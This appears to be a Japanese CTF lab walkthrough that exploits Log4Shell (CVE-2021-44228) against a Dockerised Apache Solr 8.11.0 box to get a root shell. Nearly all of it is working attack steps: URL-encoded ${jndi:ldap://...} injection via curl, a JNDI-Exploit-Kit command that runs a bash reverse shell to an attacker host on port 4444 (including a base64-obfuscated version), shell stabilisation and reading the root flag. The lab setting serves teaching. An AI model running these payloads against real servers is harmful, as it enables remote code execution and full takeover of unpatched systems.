# 02. box2 — Log4Shell (CVE-2021-44228)

> 対象は **box2-log4shell（Apache Solr 8.11.0 / Log4j 2.14.1）**。攻撃箱→対象は
> **`box2-log4shell.local:8983`**（短い `box2-log4shell` も可）。ブラウザは**ホストの `http://localhost:8983`**。
> box1 の「手作業の kill chain」に対し、box2 は **有名 CVE の一撃 RCE（しかも root）**。

## 0. 準備
```bash
make up        # 初回は vulhub/solr:8.11.0 を取得（amd64 のみ → Apple Silicon はエミュレーションで起動やや遅め）
make attack    # 攻撃箱に入る（kali@attacker）
# JNDI サーバ(JNDI-Exploit-Kit)を取得（取得と sha256 整合チェックだけ。ここでは起動しない）
~/exploits/box2/fetch-jndi-kit.sh
```
> `make ps` で `lab-box2-log4shell` が up を確認。ブラウザ `http://localhost:8983` で Solr 管理 UI が開く
> （＝これから攻撃する的の姿を見ておく）。tmux で**ペインを3枚**用意すると進めやすい。

## 1. 攻撃面の確認
Solr 管理 API は受け取った `action` の値をそのままログに出す。Log4j の JNDI ルックアップが発火する入口:
```
GET /solr/admin/cores?action=<ここにペイロード>
```
⚠️ **ペイロードは必ず URL エンコードして送る**。`${ }` の `{` `}` は URL では不正文字で、素で送ると
Jetty がこれらを**落として** `${jndi:...}` が `$jndi:...` になり、log4j が発火しない（これが初回ハマりどころ）。
`curl -G --data-urlencode` を使えば自動で `%7B`/`%7D` に変換される。

## 2. まず「発火」を確認する（RCE の前に）
`${jndi:...}` が本当に外へ出て行くかを先に見る。**この段階では kit を起動せず**、素の `nc` を 1389 で
待ち受けて着信だけ見る（LDAP は喋らないが、着信＝ルックアップ発火の証拠）。
```bash
# ペインA（kit はまだ起動しない。1389 は後で kit が使うので、nc を使うときは kit を止めておく）
nc -lvnp 1389
```
別ペインから URL エンコードして注入する:
```bash
curl -s -G 'http://box2-log4shell.local:8983/solr/admin/cores' \
  --data-urlencode 'action=${jndi:ldap://attacker:1389/x}'
```
- **判定は HTTP 応答ではなく、ペインA の `nc` に接続が来るか**。来れば発火（対象が attacker:1389 へ問い合わせた）。
  応答は HTTP 400 が返るが、**400 自体は判定材料にならない**（Solr は未知の action 名なら payload 無しでも 400 を返す）。
- 確認できたら `nc` を止める（次で 1389 を kit が使う）。

## 3. JNDI サーバと受け口を起動（kit は常駐サーバ＝止まらないのが正常）
```bash
# ペインB: リバースシェルの受け口
nc -lvnp 4444

# ペインC: JNDI サーバ（-C=対象で実行させるコマンド。-L/-J/-R=LDAP/HTTP/RMI の待受アドレス IP:PORT）
#   ※ 常駐して待ち受ける。プロンプトに戻らないのが正常。止めるのは Ctrl-C。
java -jar ~/exploits/box2/JNDI-Exploit-Kit.jar \
  -C 'bash -i >& /dev/tcp/attacker/4444 0>&1' \
  -L attacker:1389 -J attacker:8180 -R attacker:1099
```
- 起動すると各 JDK 向けの JNDI リンク一覧が印字される。box2 は **JDK 1.8.0_102（8u191 未満＝
  trustURLCodebase true）**なので、**`Target environment(Build in JDK 1.8 whose trustURLCodebase is true):`
  の直下に出る `ldap://attacker:1389/....` リンク**を 1 本控える（ref は**起動のたびに変わる**。
  再起動したら新しい ref を使う）。
- `-L/-J/-R` を**省略すると攻撃箱の IP（labnet, 例 172.18.0.3）を自動検出**してリンクを出す。
  それでも box2 から届くので省略版でも可。※ pimps フォークに `-A` は無い（parse failed になる）。
- `-C` の素の形（`bash -i >& ...`）で返らないときは base64 版に替える:
  `-C 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9hdHRhY2tlci80NDQ0IDA+JjE=}|{base64,-d}|{bash,-i}'`

## 4. 注入 → RCE → リバースシェル（root）
控えた **JDK 1.8 向け** `ldap://...` リンクを `${jndi:` の直後に**そのまま1回だけ**置き、**URL エンコードで**注入する。
⚠️ よくある失敗: 雛形の `ldap://attacker:1389/` を残したままリンク全体を貼ると
`...1389/ldap://attacker:1389/...` と**二重**になり刺さらない。入れるのは `${jndi:<リンク全体>}` だけ。
```bash
# 別ペイン（ペインA など）から。96bire は「今の kit」の JDK1.8 ref に置き換える
curl -s -G 'http://box2-log4shell.local:8983/solr/admin/cores' \
  --data-urlencode 'action=${jndi:ldap://attacker:1389/96bire}'
```
→ 対象が LDAP 参照をたどり attacker:8180 から `ExecTemplateJDK8.class` を取得・実行し、
ペインB の `nc -lvnp 4444` に**シェルが返る**。ペインC の kit にも
`[LDAPSERVER] >> Send LDAP reference result ...` / `[JETTYSERVER]>> Received a request ...` が出る。
```bash
# 返ってきたシェルで確認
id            # → uid=0(root)  ← このイメージの Solr は root 実行なので一撃で root
hostname      # → box2-log4shell
```
> box1 は権限昇格を重ねて root に到達したが、box2 は**有名 CVE 一撃で即 root**。この対比が学びどころ。

## 5. シェルの安定化（box1 で学んだ方法を試す）
box2 にも `python3` が入っているので、**box1 と同じ PTY 安定化**がそのまま使える（学んだ手口の再利用）。
```bash
# ── ターゲット側（返ってきた dumb shell 内で）
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z で一旦ローカル（攻撃箱）へ戻す
# ── 攻撃箱側
stty raw -echo; fg
# （Enter を一度押す）ターゲットに戻ったら端末を整える
export TERM=xterm
stty rows 50 cols 200     # 攻撃箱の `stty -a` で見た実サイズに合わせる
```
> python3 が無い環境もあるので、代替の `script -qc /bin/bash /dev/null`（これも Ctrl-Z→`stty raw -echo; fg`）も
> 引き出しに入れておくとよい。抜けて端末が乱れたら、攻撃箱側で（表示されなくても）`reset` と打って Enter。

## 6. フラグ回収 → 侵入完了
section 4 で既に root。あとは box1 と同じ“お作法”で root 専用のフラグを読む。
```bash
id                     # → uid=0(root) を再確認
cat /root/root.txt     # → フラグ（CTF 定番。固定ハッシュ）
```
→ **フラグゲットで侵入完了。**

## 付録A. うまく発火しない / シェルが返らない
- **最頻出: URL エンコードし忘れ**。素で `?action=${jndi:...}` を送ると `{}` が落ちて発火しない。
  必ず `curl -G --data-urlencode 'action=...'`。応答 `msg` が `$jndi:...`（`{}`無し）なら未発火、
  `ldap://...` に化けていれば発火している。ただし**確実な判定は kit のコールバックログ**。
- **`address already in use (1389)`** → 以前の kit が残って掴んでいる。`pkill -f JNDI-Exploit-Kit`
  で止めてから起動し直す。`nc -lvnp 1389` を使うときも kit を止めてから。
- **ref を使い回していないか**。kit は再起動のたびに ref を再生成する。必ず「今の起動」の ref を使う。
- 名前解決/到達性 → 攻撃箱から `getent hosts box2-log4shell.local`。box2→攻撃箱は
  ホスト側で `docker compose exec box2-log4shell bash -c '(exec 3<>/dev/tcp/attacker/1389)&&echo OPEN||echo NG'`
  （kit を起動した状態で OPEN になるのが正常）。
- 控えたリンクは **「JDK 1.8 whose trustURLCodebase is true」向け** を使う（`rmi://...` の Tomcat DBCP
  バイパス系は Solr では刺さらない）。
- リバースシェルが返らない → `-C` を base64 版（手順3）に替える。

## 付録B. nc が残った場合
box1 と同じ。別ターミナルで攻撃箱に入り、残った待ち受けを止める。
```bash
make attack
pgrep -a nc ; pkill nc ; pkill -f JNDI-Exploit-Kit ; reset
```

## 学びどころ
アプリ本体ではなく**ロギングライブラリ(Log4j)の 1 行**が、入力の `${jndi:...}` を解釈して外部の
クラスを読み込み・実行してしまう。入口（Solr の `action`）は「ただのログ」。**信頼できない文字列を
ログに素通しする怖さ**と、JDK の `trustURLCodebase` 既定変更（8u191〜）で塞がれた背景を押さえる。
